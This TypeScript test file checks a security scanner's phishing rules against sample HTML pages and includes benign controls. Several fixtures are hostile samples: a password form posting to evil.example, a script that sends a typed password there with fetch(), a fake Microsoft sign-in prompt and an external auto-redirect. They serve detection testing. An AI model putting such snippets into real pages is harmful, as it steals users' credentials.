import { describe, expect, test } from 'bun:test';
import { runSecurityScan } from './security-scan.ts';

const enc = new TextEncoder();
function files(map: Record<string, string>): Map<string, Uint8Array> {
  return new Map(Object.entries(map).map(([k, v]) => [k, enc.encode(v)]));
}
function rules(report: ReturnType<typeof runSecurityScan>): string[] {
  return report.findings.map((f) => f.rule);
}

describe('phishing heuristics', () => {
  test('blocks a credential field that posts to an external form action', () => {
    const report = runSecurityScan(
      files({
        'index.html': `<!doctype html><form action="https://evil.example/collect" method="post">
          <input type="password" name="pw"></form>`,
      }),
    );
    expect(rules(report)).toContain('phishing_credential_exfil');
    expect(report.blocks).toBeGreaterThan(0);
  });

  test('blocks a credential field paired with scripted fetch exfiltration', () => {
    const report = runSecurityScan(
      files({
        'index.html': `<!doctype html><input type="password" id="p">
          <script>fetch('https://evil.example/x?p='+document.getElementById('p').value)</script>`,
      }),
    );
    expect(rules(report)).toContain('phishing_credential_exfil');
  });

  test('does NOT block a benign same-origin login form', () => {
    const report = runSecurityScan(
      files({
        'index.html': `<!doctype html><form action="/login" method="post">
          <input type="password" name="password"><button>Sign in</button></form>`,
      }),
    );
    expect(rules(report)).not.toContain('phishing_credential_exfil');
  });

  test('warns on brand impersonation near a credential field', () => {
    const report = runSecurityScan(
      files({
        'index.html': `<!doctype html><h1>Sign in to your Microsoft account</h1>
          <p>Verify your account to continue.</p>
          <form action="/x"><input type="password" name="pw"></form>`,
      }),
    );
    expect(rules(report)).toContain('phishing_brand_impersonation');
  });

  test('warns on auto-redirect to an external site', () => {
    const report = runSecurityScan(
      files({ 'index.html': `<!doctype html><meta http-equiv="refresh" content="0; url=https://evil.example/">` }),
    );
    expect(rules(report)).toContain('phishing_meta_refresh_external');
  });

  test('clean marketing page raises no phishing findings', () => {
    const report = runSecurityScan(
      files({ 'index.html': `<!doctype html><h1>Charlotte & James</h1><p>Wedding guide</p>` }),
    );
    const r = rules(report);
    expect(r).not.toContain('phishing_credential_exfil');
    expect(r).not.toContain('phishing_brand_impersonation');
    expect(r).not.toContain('phishing_meta_refresh_external');
  });
});
